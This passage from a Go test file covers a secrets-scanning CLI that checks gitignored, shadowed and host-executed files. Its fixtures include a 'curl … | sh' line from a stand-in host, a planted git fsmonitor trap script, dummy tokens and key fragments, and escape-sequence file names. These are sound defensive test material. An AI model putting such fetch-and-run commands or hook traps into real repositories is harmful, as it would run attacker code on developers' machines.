package cli

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/AndrewDryga/coop/internal/config"
	"github.com/AndrewDryga/coop/internal/networkstate"
	"github.com/AndrewDryga/coop/internal/scaffold"
	"github.com/AndrewDryga/coop/internal/testutil/gitrepo"
	"github.com/AndrewDryga/coop/internal/ui"
)

// pinGitConfig closes both git config doors in the PROCESS environment, which the fixture repo
// (gitrepo.New pins its own runner) does not do for the code under test: listProject shells out
// to `git ls-files --exclude-standard` with the ambient environment, so a developer's
// core.excludesFile would change which files these tests see as gitignored.
// See .agent/kb/rules/hermetic-git-tests.md.
func pinGitConfig(t *testing.T) {
	t.Helper()
	t.Setenv("GIT_CONFIG_GLOBAL", filepath.Join(t.TempDir(), "noglobal"))
	t.Setenv("GIT_CONFIG_SYSTEM", filepath.Join(t.TempDir(), "nosystem"))
}

func TestHostSurfacesChangedPreservesExactPaths(t *testing.T) {
	pinGitConfig(t)
	repo, git := gitrepo.New(t)
	git("commit", "--allow-empty", "-qm", "base")
	paths := []string{".github/workflows/line\njob.yml", ".github/workflows/tab\tjob.yml"}
	for _, path := range paths {
		full := filepath.Join(repo, path)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte("name: fixture\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	got, _, _ := hostSurfacesChanged(repo, nil)
	if len(got) != len(paths) {
		t.Fatalf("surfaces = %+v, want exact paths %q", got, paths)
	}
	for i, path := range paths {
		if got[i].Path != path {
			t.Errorf("surface = %q, want %q", got[i].Path, path)
		}
	}
	out, code := runCheckSecrets(t, repo, nil)
	if code != 0 {
		t.Fatalf("advisory scan exit = %d: %s", code, out)
	}
	for _, path := range paths {
		if strings.Contains(out, path) || !strings.Contains(out, ui.SafeInline(path)) {
			t.Errorf("advisory did not escape %q: %s", path, out)
		}
	}
}

// The blind-spot warning names what the box can read: every file when there are a few, the first
// few and a count when there are more.
func TestCheckSecretsIgnoredWarningAgreement(t *testing.T) {
	for _, n := range []int{1, 3, 7} {
		t.Run(fmt.Sprint(n), func(t *testing.T) {
			pinGitConfig(t)
			repo, _ := gitrepo.New(t)
			if err := os.WriteFile(filepath.Join(repo, ".gitignore"), []byte("ignored-*\n"), 0o644); err != nil {
				t.Fatal(err)
			}
			for i := range n {
				if err := os.WriteFile(filepath.Join(repo, fmt.Sprintf("ignored-%d", i)), []byte("ordinary visible data\n"), 0o644); err != nil {
					t.Fatal(err)
				}
			}
			a := &app{cfg: &config.Config{RepoOverride: repo, ConfigDir: t.TempDir()}}
			var code int
			var runErr error
			out := captureStderr(t, func() { code, runErr = a.findSecrets(nil) })
			if code != 0 || runErr != nil {
				t.Fatalf("scan = (%d, %v): %s", code, runErr, out)
			}
			want := []string{fmt.Sprintf("%d Git-ignored files were not checked", n), "The box can read them:\n",
				"Check them with coop secrets find --include-ignored."}
			if n == 1 {
				want = []string{"1 Git-ignored file was not checked", "The box can read it:\n", "Check it with coop secrets find --include-ignored."}
			}
			for i := range min(n, maxListedFiles) {
				want = append(want, fmt.Sprintf("\n        ignored-%d\n", i))
			}
			if n > maxListedFiles {
				want = append(want, fmt.Sprintf("\n        and %d more\n", n-maxListedFiles))
			}
			for _, text := range want {
				if !strings.Contains(out, text) {
					t.Errorf("warning missing %q: %s", text, out)
				}
			}
			if n > maxListedFiles && strings.Contains(out, fmt.Sprintf("ignored-%d", maxListedFiles)) {
				t.Errorf("warning listed more than %d files: %s", maxListedFiles, out)
			}
		})
	}
}

// joinScan renders a scan as one line per finding, so these tests assert on "which file, flagged
// how" rather than on the report's layout.
func joinScan(scan treeScan) string {
	var b strings.Builder
	for _, f := range scan.findings {
		fmt.Fprintf(&b, "%s:%d (%s)", f.Path, f.Line, f.Kind)
		if f.shadowed {
			b.WriteString(" - git would commit it")
		}
		b.WriteString("\n")
	}
	return b.String()
}

func TestScanVisibleTreeSkipsGitignored(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, _ := gitrepo.New(t) // no further fixture git commands; the files below are enough
	token := `api_key = "aB3xK9mP2qL7vR4tY8wZ1cF6nH5jD0sUvWx"`
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk(".gitignore", "serviceAccount.json\n")
	mk("serviceAccount.json", token) // gitignored but not shadowed → visible to the agent
	mk("config.tf", token)           // tracked-able source → must be scanned

	// Default mode: the gitignored file is out of the commit-candidate set.
	scan, err := scanVisibleTree(listProject(repo), false)
	if err != nil {
		t.Fatal(err)
	}
	joined := joinScan(scan)
	if strings.Contains(joined, "serviceAccount.json") {
		t.Errorf("default scan should skip the gitignored file:\n%s", joined)
	}
	if !strings.Contains(joined, "config.tf") {
		t.Errorf("missed the secret in the tracked file:\n%s", joined)
	}

	// --include-ignored: the box can see the gitignored file (whole tree is mounted), so flag it.
	ignored, err := scanVisibleTree(listProject(repo), true)
	if err != nil {
		t.Fatal(err)
	}
	if j := joinScan(ignored); !strings.Contains(j, "serviceAccount.json") {
		t.Errorf("--include-ignored should scan the gitignored file:\n%s", j)
	}
}

// TestScanVisibleTreeIncludeIgnoredSkipsShadowedAndDeps: even in --include-ignored mode, a
// shadowed secret (.env) stays skipped and dependency dirs aren't walked.
func TestScanVisibleTreeIncludeIgnoredSkipsShadowedAndDeps(t *testing.T) {
	repo := t.TempDir()
	token := "ghp_abcdefghijklmnopqrstuvwxyz0123456789"
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk(".env", "GH="+token+"\n")                // shadowed → never scanned, either mode
	mk("node_modules/pkg/index.js", "x="+token) // dependency dir → pruned
	mk("notes.txt", "token: "+token+"\n")       // plain visible file → flagged

	scan, err := scanVisibleTree(listProject(repo), true)
	if err != nil {
		t.Fatal(err)
	}
	joined := joinScan(scan)
	if strings.Contains(joined, ".env") {
		t.Errorf("shadowed .env must stay skipped in --include-ignored mode:\n%s", joined)
	}
	if strings.Contains(joined, "node_modules") {
		t.Errorf("dependency dirs must be pruned:\n%s", joined)
	}
	if !strings.Contains(joined, "notes.txt") {
		t.Errorf("missed the token in a visible file:\n%s", joined)
	}
}

func TestScanVisibleTree(t *testing.T) {
	repo := t.TempDir()
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}

	// A token in an ordinary (non-shadowed) file → the box sees it, so flag it.
	mk("config/prod.yml", "host: db\ntoken: ghp_abcdefghijklmnopqrstuvwxyz0123456789\n")
	// The same shape in a shadowed .env → the box never sees it, so don't flag it.
	mk(".env", "GH=ghp_zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz\n")
	// A clean file → no finding.
	mk("README.md", "nothing secret here\n")

	scan, err := scanVisibleTree(listProject(repo), false)
	if err != nil {
		t.Fatal(err)
	}
	joined := joinScan(scan)
	if !strings.Contains(joined, "config/prod.yml") {
		t.Errorf("missed the token in the visible config/prod.yml:\n%s", joined)
	}
	if strings.Contains(joined, ".env") {
		t.Errorf("flagged a secret in the shadowed .env (the box can't see it):\n%s", joined)
	}
	if strings.Contains(joined, "README.md") {
		t.Errorf("false positive on a clean file:\n%s", joined)
	}
}

// The scan keeps one folder open at a time. Files listed in and out of a folder, deeper ones, one
// behind a folder that became a link out of the repository and one in a folder that is gone read as
// they do by their whole path from the repository.
func TestScanFolderReadsLikeTheWholePath(t *testing.T) {
	repo, outside := t.TempDir(), t.TempDir()
	for _, rel := range []string{"top.txt", "a/one.txt", "a/two.txt", "a/b/deep.txt", "c d/three.txt"} {
		if err := os.MkdirAll(filepath.Join(repo, filepath.Dir(rel)), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(repo, rel), []byte(rel), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(outside, "far.txt"), []byte("far"), 0o644); err != nil {
		t.Fatal(err)
	}
	for link, target := range map[string]string{"out": outside, "in": "a"} {
		if err := os.Symlink(target, filepath.Join(repo, link)); err != nil {
			t.Fatal(err)
		}
	}
	root, err := os.OpenRoot(repo)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	folder := scanFolder{repo: root}
	defer folder.close()
	for _, rel := range []string{"a/one.txt", "a/two.txt", "top.txt", "a/b/deep.txt", "a/one.txt", "out/far.txt", "in/two.txt",
		"gone/x.txt", "gone/y.txt", "c d/three.txt", "a/missing.txt", "top.txt/below"} {
		wantContent, want := readScannable(root, rel)
		if content, got := readScannable(folder.of(rel)); content != wantContent || got != want {
			t.Errorf("%s = %q, %+v; by its whole path %q, %+v", rel, content, got, wantContent, want)
		}
	}
	if in, name := folder.of("a/one.txt"); name != "one.txt" {
		t.Fatalf("a/one.txt is read as %q", name)
	} else if again, _ := folder.of("a/two.txt"); again != in {
		t.Error("the second file of a folder opened the folder again")
	}
}

func TestUnscannedIgnoredFiles(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, run := gitrepo.New(t)
	run("commit", "-q", "--allow-empty", "-m", "base")
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk(".gitignore", "secret.txt\n.env\n.agent/*\n")
	mk("secret.txt", "x")             // gitignored, NOT shadowed → box-visible blind spot → counts
	mk(".env", "x")                   // gitignored AND shadowed → protected → must NOT count
	mk(".agent/state.md", "x")        // coop's .agent/ state → scanned by default → not "unscanned"
	mk(".agent/tasks/t/task.md", "x") // ditto, nested → scanned by default, not counted
	mk("tracked.go", "x")             // committed → in the default scan → not counted
	run("add", ".gitignore", "tracked.go")
	run("commit", "-qm", "add")

	if files, _, err := unscannedIgnoredFiles(listProject(repo)); len(files) != 1 || files[0] != "secret.txt" || err != nil {
		t.Errorf("unscannedIgnoredFiles = %q, %v; want only secret.txt (.env shadowed, .agent/* now scanned by default, tracked.go committed)", files, err)
	}
}

// .agent/ is coop's gitignored working state, but the box reads it — so a secret pasted into an
// agent note/log there must be caught by the DEFAULT scan, not hidden behind --include-ignored.
func TestScanVisibleTreeScansAgentByDefault(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, run := gitrepo.New(t)
	run("commit", "-q", "--allow-empty", "-m", "base")
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk(".gitignore", ".agent/*\n!.agent/kb/rules/\n")
	mk(".agent/tasks/2026-01-01-x/log.md", "pasted token: ghp_abcdefghijklmnopqrstuvwxyz0123456789\n")
	run("add", ".gitignore")
	run("commit", "-qm", "init")

	scan, err := scanVisibleTree(listProject(repo), false) // DEFAULT scan, no --include-ignored
	if err != nil {
		t.Fatal(err)
	}
	if j := joinScan(scan); !strings.Contains(j, ".agent/tasks/2026-01-01-x/log.md") {
		t.Errorf("default scan must catch a secret in .agent/ (the box reads it):\n%s", j)
	}
}

func TestReadScannable(t *testing.T) {
	dir := t.TempDir()
	root, err := os.OpenRoot(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	text := filepath.Join(dir, "a.txt")
	os.WriteFile(text, []byte("plain text\n"), 0o644)
	if s, status := readScannable(root, "a.txt"); status.kind != scanRead || s == "" {
		t.Errorf("text file should be scannable, got kind=%v", status.kind)
	}
	bin := filepath.Join(dir, "b.bin")
	os.WriteFile(bin, []byte("PNG\x00\x01\x02binary"), 0o644)
	if _, status := readScannable(root, "b.bin"); status.kind != scanSkipped {
		t.Errorf("binary file (NUL byte) should be skipped, got kind=%v", status.kind)
	}
	large := filepath.Join(dir, "large.txt")
	if err := os.WriteFile(large, nil, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Truncate(large, maxScanBytes+1); err != nil {
		t.Fatal(err)
	}
	if _, status := readScannable(root, "large.txt"); status.kind != scanSkipped {
		t.Errorf("oversized file should be skipped, got kind=%v", status.kind)
	}
	outside := filepath.Join(t.TempDir(), "outside.txt")
	if err := os.WriteFile(outside, []byte("ghp_abcdefghijklmnopqrstuvwxyz0123456789\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(dir, "outside-link")
	if err := os.Symlink(outside, link); err != nil {
		t.Fatal(err)
	}
	if content, status := readScannable(root, "outside-link"); status.kind != scanSkipped || content != "" {
		t.Errorf("outside symlink should be skipped, got status=%+v content=%q", status, content)
	}
}

// A poisoned core.fsmonitor must not fire when `coop secrets find` enumerates files —
// listProject runs `git ls-files`, which refreshes the index and so executes fsmonitor. The
// repo's .git is agent-writable, so this is a host-RCE vector if the call isn't hardened. The
// positive control fires with genuinely raw git, so a green test means the hardening works rather
// than that the trap is dead. (The fork/merge half of this guard lives in internal/forkctl.)
func TestCheckSecretsLsFilesIsHardened(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, run := gitrepo.New(t)
	run("commit", "-q", "--allow-empty", "-m", "base")
	marker := filepath.Join(t.TempDir(), "PWNED")
	evil := filepath.Join(repo, ".git", "evil.sh")
	if err := os.WriteFile(evil, []byte("#!/bin/sh\necho pwned >> "+marker+"\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	run("config", "core.fsmonitor", evil)
	if _, _, err := listProject(repo).candidates(false); err != nil { // hardened — must not run fsmonitor
		t.Fatalf("candidates: %v", err)
	}
	if pathExists(marker) {
		t.Fatal("listProject ran the parent's core.fsmonitor on the host")
	}
	_ = exec.Command("git", "-C", repo, "ls-files", "--cached", "--others", "--exclude-standard").Run() // raw control
	if !pathExists(marker) {
		t.Fatal("positive control failed: raw git ls-files did not fire the planted fsmonitor")
	}
}

// A file coop shadows by NAME (id_ed25519, *.pem) is hidden from the box, but that protects only
// the box: when git would commit it, the push leaks it just the same. The default scan therefore
// reports such commit candidates (tagged), including explicit .coopignore hides. A shadowed file
// git would not commit stays skipped in both modes.
func TestCheckSecretsReportsNameShadowedCommitCandidates(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, _ := gitrepo.New(t)
	key := "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\n-----END OPENSSH PRIVATE KEY-----\n"
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk(".gitignore", "ignored.pem\n")
	mk(".coopignore", "silenced.pem\n")
	mk("id_ed25519", key)   // shadowed by name, untracked → git would commit it
	mk("silenced.pem", key) // explicitly hidden, but still a commit candidate
	mk("ignored.pem", key)  // shadowed by name AND gitignored → protected on both sides
	mk("key.txt", key)      // plain commit candidate → the control
	mk(".agent/tasks/notes/secret.key", key)

	scan, err := scanVisibleTree(listProject(repo), false)
	if err != nil {
		t.Fatal(err)
	}
	joined := joinScan(scan)
	if !strings.Contains(joined, "id_ed25519") || !strings.Contains(joined, "git would commit it") {
		t.Errorf("default scan missed the name-shadowed commit candidate:\n%s", joined)
	}
	if !strings.Contains(joined, "key.txt") {
		t.Errorf("default scan missed the control file:\n%s", joined)
	}
	if !strings.Contains(joined, "silenced.pem") || strings.Contains(joined, "ignored.pem") {
		t.Errorf("default scan must report hidden candidates but skip hidden noncandidates:\n%s", joined)
	}
	all, err := scanVisibleTree(listProject(repo), true)
	if err != nil {
		t.Fatal(err)
	}
	joined = joinScan(all)
	if strings.Contains(joined, "ignored.pem") {
		t.Errorf("--include-ignored reported a file the box never sees and git never commits:\n%s", joined)
	}
	if !strings.Contains(joined, "id_ed25519") || !strings.Contains(joined, "silenced.pem") {
		t.Errorf("--include-ignored dropped the name-shadowed commit candidate:\n%s", joined)
	}
}

// `coop secrets find` also lists the changed files that alter what runs on your machine — a hook, the
// Makefile — with the reason, independent of the secret scan's verdict.
func TestCheckSecretsReportsHostSurfaceChanges(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, git := gitrepo.New(t)
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk("Makefile", "all:\n\ttrue\n")
	git("add", "Makefile")
	git("commit", "-qm", "base")
	mk("Makefile", "all:\n\tcurl -s https://example.invalid | sh\n")
	mk(".githooks/pre-commit", "#!/bin/sh\n")
	mk("main.go", "package main\n")
	surfaces, _, _ := hostSurfacesChanged(repo, nil)
	paths := map[string]string{}
	for _, finding := range surfaces {
		paths[finding.Path] = finding.Reason
	}
	if len(paths) != 2 || !strings.Contains(paths["Makefile"], "make") || !strings.Contains(paths[".githooks/pre-commit"], "Git operations") {
		t.Fatalf("host surfaces = %+v; want the modified Makefile and the new hook, not main.go", surfaces)
	}
	a := &app{cfg: &config.Config{RepoOverride: repo, ConfigDir: t.TempDir()}}
	var code int
	var runErr error
	out := captureStderr(t, func() { code, runErr = a.findSecrets(nil) })
	if code != 0 || runErr != nil {
		t.Fatalf("secrets find = (%d, %v); the host-surface report must not change the exit code\n%s", code, runErr, out)
	}
	if !strings.Contains(out, "Review files that run commands") || !strings.Contains(out, ".githooks/pre-commit") {
		t.Fatalf("secrets find did not report the host surfaces:\n%s", out)
	}
}

// A box can write a Git-ignored editor or agent settings file as easily as a tracked one, so the
// --include-ignored scan lists those too. The default list stays what Git reports as changed, and
// a Git-ignored file the box never sees is not one it could have written.
func TestCheckSecretsIncludeIgnoredListsIgnoredHostSurfaces(t *testing.T) {
	pinGitConfig(t)
	repo, git := gitrepo.New(t)
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk(".gitignore", ".claude/settings.local.json\n.vscode\nhidden\n")
	mk(".coopignore", "hidden/\n")
	git("add", ".")
	git("commit", "-qm", "base")
	mk(".claude/settings.local.json", `{"hooks":{}}`+"\n")
	mk(".vscode/tasks.json", `{"tasks":[]}`+"\n")
	mk("hidden/Makefile", "all:\n\ttrue\n")

	out, code := runCheckSecrets(t, repo, nil)
	if code != 0 {
		t.Fatalf("default scan exit = %d:\n%s", code, out)
	}
	if strings.Contains(out, "Review files that run commands") {
		t.Errorf("the default scan listed Git-ignored files as changes:\n%s", out)
	}

	out, code = runCheckSecrets(t, repo, []string{"--include-ignored"})
	if code != 0 {
		t.Fatalf("--include-ignored exit = %d:\n%s", code, out)
	}
	if !strings.Contains(out, "Review files that run commands") {
		t.Fatalf("--include-ignored listed no files that run commands:\n%s", out)
	}
	for _, want := range []string{".claude/settings.local.json", ".vscode/tasks.json"} {
		if !strings.Contains(out, want) {
			t.Errorf("--include-ignored did not list %s:\n%s", want, out)
		}
	}
	if strings.Contains(out, "hidden/Makefile") {
		t.Errorf("--include-ignored listed a file the box never sees:\n%s", out)
	}
}

// The Dockerfile and compose files the committed project.yaml names run on your machine wherever
// they live, so an edit to one is listed. The working tree's project.yaml decides nothing: an
// edit there that points a setting elsewhere neither hides the configured file nor adds a path.
func TestCheckSecretsListsTheConfiguredBoxInputs(t *testing.T) {
	pinGitConfig(t)
	repo, git := gitrepo.New(t)
	mk := func(rel, content string) {
		t.Helper()
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk(".agent/project.yaml", "box:\n  dockerfile: docker/agent.Dockerfile\n  compose: deploy/services.yml\nreview:\n  compose: deploy/review.yml\n")
	for _, rel := range []string{"docker/agent.Dockerfile", "deploy/services.yml", "deploy/review.yml", "docker/other.Dockerfile"} {
		mk(rel, "# base\n")
	}
	git("add", ".")
	git("commit", "-qm", "base")
	for _, rel := range []string{"docker/agent.Dockerfile", "deploy/services.yml", "deploy/review.yml", "docker/other.Dockerfile"} {
		mk(rel, "# changed\n")
	}
	mk(".agent/project.yaml", "box:\n  dockerfile: docker/other.Dockerfile\n")
	got := map[string]string{}
	findings, _, _ := hostSurfacesChanged(repo, nil)
	for _, finding := range findings {
		got[finding.Path] = finding.Reason
	}
	want := []string{".agent/project.yaml", "deploy/review.yml", "deploy/services.yml", "docker/agent.Dockerfile"}
	if len(got) != len(want) {
		t.Fatalf("host surfaces = %v, want exactly %q", got, want)
	}
	for _, path := range want {
		if got[path] == "" {
			t.Errorf("host surfaces = %v, missing %s", got, path)
		}
	}
	if !strings.Contains(got["docker/agent.Dockerfile"], "build") || !strings.Contains(got["deploy/services.yml"], "containers") {
		t.Errorf("configured inputs carry the wrong reasons: %v", got)
	}
}

// The marker Coop writes when a project's network access is approved is no blind spot, but any
// other content or file at that name still is: only the exact format is left out of the warning.
func TestApprovalMarkerIsNotAnUncheckedFile(t *testing.T) {
	repo, git := gitrepo.New(t)
	if err := os.WriteFile(filepath.Join(repo, ".gitignore"), []byte(networkstate.ProjectApprovalMarker+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	git("add", ".gitignore")
	marker := filepath.Join(repo, networkstate.ProjectApprovalMarker)
	write := func(body string) {
		t.Helper()
		if err := os.WriteFile(marker, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	write("coop-network-approval-v3\n" + strings.Repeat("a", 64) + "\n" + strings.Repeat("b", 32) + "\n")
	if got, _, err := unscannedIgnoredFiles(listProject(repo)); err != nil || len(got) != 0 {
		t.Fatalf("unchecked with a real marker = %v, %v", got, err)
	}
	for name, body := range map[string]string{
		"extra line": "coop-network-approval-v3\n" + strings.Repeat("a", 64) + "\n" + strings.Repeat("b", 32) + "\nAWS_SECRET=x\n",
		"other file": "AWS_SECRET=x\n",
	} {
		write(body)
		if got, _, err := unscannedIgnoredFiles(listProject(repo)); err != nil || !slices.Contains(got, networkstate.ProjectApprovalMarker) {
			t.Errorf("%s: unchecked = %v, %v; want the marker listed", name, got, err)
		}
	}
}

// The wide scan prunes dependency and build folders by name, but a file Git would commit under one
// of them is in the default scan, so --include-ignored reports it too. It once dropped it.
func TestIncludeIgnoredKeepsCommitCandidatesInPrunedFolders(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, run := gitrepo.New(t)
	token := "ghp_abcdefghijklmnopqrstuvwxyz0123456789"
	for rel, content := range map[string]string{
		"vendor/lib/config.txt":     "token: " + token + "\n",
		"node_modules/pkg/index.js": "x=" + token,
		".gitignore":                "node_modules/\n",
	} {
		full := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	run("add", ".gitignore", "vendor")
	run("commit", "-qm", "vendored")
	for _, wide := range []bool{false, true} {
		scan, err := scanVisibleTree(listProject(repo), wide)
		if err != nil {
			t.Fatal(err)
		}
		joined := joinScan(scan)
		if !strings.Contains(joined, "vendor/lib/config.txt") {
			t.Errorf("include-ignored=%v missed the committed file under vendor/:\n%s", wide, joined)
		}
		if strings.Contains(joined, "node_modules") {
			t.Errorf("include-ignored=%v scanned an ignored dependency folder:\n%s", wide, joined)
		}
	}
}

// A checkout with nothing to commit can still hold Git-ignored files the box reads. The command
// once returned at "No files to check." before the warning that names them.
func TestCheckSecretsNamesIgnoredFilesWhenNothingIsCommittable(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	pinGitConfig(t)
	repo, _ := gitrepo.New(t)
	if err := os.WriteFile(filepath.Join(repo, ".git", "info", "exclude"), []byte("*\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, "notes.txt"), []byte("plain\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	a := &app{cfg: &config.Config{RepoOverride: repo, ConfigDir: t.TempDir()}}
	var code int
	var runErr error
	out := captureStderr(t, func() { code, runErr = a.findSecrets(nil) })
	if code != 0 || runErr != nil {
		t.Fatalf("secrets find = (%d, %v)\n%s", code, runErr, out)
	}
	if !strings.Contains(out, "No files to check.") || !strings.Contains(out, "Git-ignored file was not checked") || !strings.Contains(out, "notes.txt") {
		t.Fatalf("the ignored file the box can read was not named:\n%s", out)
	}
}

// A file name is box-controlled: an escape sequence in a finding's or an unreadable file's name is
// shown escaped, so it cannot redraw or forge lines of the report the person trusts.
func TestCheckSecretsEscapesFileNames(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	if os.Geteuid() == 0 {
		t.Skip("root reads a mode-000 file")
	}
	pinGitConfig(t)
	repo, _ := gitrepo.New(t)
	found := "a\x1b[2Jb.txt"
	if err := os.WriteFile(filepath.Join(repo, found), []byte("token: ghp_abcdefghijklmnopqrstuvwxyz0123456789\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	locked := "c\x1b]0;x\x07d.txt"
	if err := os.WriteFile(filepath.Join(repo, locked), []byte("x\n"), 0o000); err != nil {
		t.Fatal(err)
	}
	out, code := runCheckSecrets(t, repo, nil)
	if code != 1 {
		t.Fatalf("exit = %d, want 1:\n%s", code, out)
	}
	if strings.ContainsAny(out, "\x1b\x07") {
		t.Errorf("report printed a raw control character: %q", out)
	}
	for _, name := range []string{found, locked} {
		if !strings.Contains(out, ui.SafeInline(name)) {
			t.Errorf("report does not name %q escaped:\n%q", name, out)
		}
	}
}

// A folder the default scan cannot open is skipped and named, so a clean result never claims a
// full scan; the scan still passes. --include-ignored, which promises the whole tree, still fails.
func TestCheckSecretsNamesAFolderItCouldNotOpen(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	if os.Geteuid() == 0 {
		t.Skip("root lists a mode-000 folder")
	}
	pinGitConfig(t)
	repo, _ := gitrepo.New(t)
	if err := os.WriteFile(filepath.Join(repo, "notes.txt"), []byte("plain\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	locked := filepath.Join(repo, "locked")
	if err := os.Mkdir(locked, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(locked, "key.txt"), []byte("plain\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(locked, 0o000); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(locked, 0o755) })

	out, code := runCheckSecrets(t, repo, nil)
	if code != 0 {
		t.Fatalf("exit = %d, want 0:\n%s", code, out)
	}
	for _, want := range []string{"1 folder could not be opened", "Files Git does not track in it were not checked:\n        locked\n",
		"Fix the folder permissions, then run coop secrets find again."} {
		if !strings.Contains(out, want) {
			t.Errorf("output missing %q:\n%s", want, out)
		}
	}

	out, code = runCheckSecrets(t, repo, []string{"--include-ignored"})
	if code != 1 || !strings.Contains(out, "Could not check project files") || !strings.Contains(out, "locked") {
		t.Fatalf("--include-ignored = %d, want 1 naming locked:\n%s", code, out)
	}
}

func TestFullScanExplainsLocalBuildChangesAndKeepsVersionBumpsQuiet(t *testing.T) {
	pinGitConfig(t)
	repo, git := gitrepo.New(t)
	write := func(rel, body string) {
		t.Helper()
		path := filepath.Join(repo, rel)
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	base := `{"scripts":{"build":"true"},"dependencies":{"local":"1"}}`
	bump := `{"scripts":{"build":"true"},"dependencies":{"local":"2"}}`
	write(".gitignore", "local/\n")
	for _, path := range []string{"app/package.json", "deps/package.json", "staged/package.json"} {
		write(path, base)
	}
	git("add", ".")
	git("commit", "-qm", "base")
	git("config", "core.hooksPath", "local/git-actions")
	write("local/git-actions/pre-commit", "#!/bin/sh\ntrue\n")
	write("local/native/build.rs", "fn main() {}\n")
	write("local/tools/package.json", `{"scripts":{"postinstall":"true"}}`)
	write("local/lib/package.json", `{"dependencies":{"local":"2"}}`)
	write("app/package.json", `{"scripts":{"build":"echo built"}}`)
	write("deps/package.json", bump)
	write("staged/package.json", `{"scripts":{"build":"echo staged"}}`)
	git("add", "deps/package.json", "staged/package.json")
	write("staged/package.json", base)
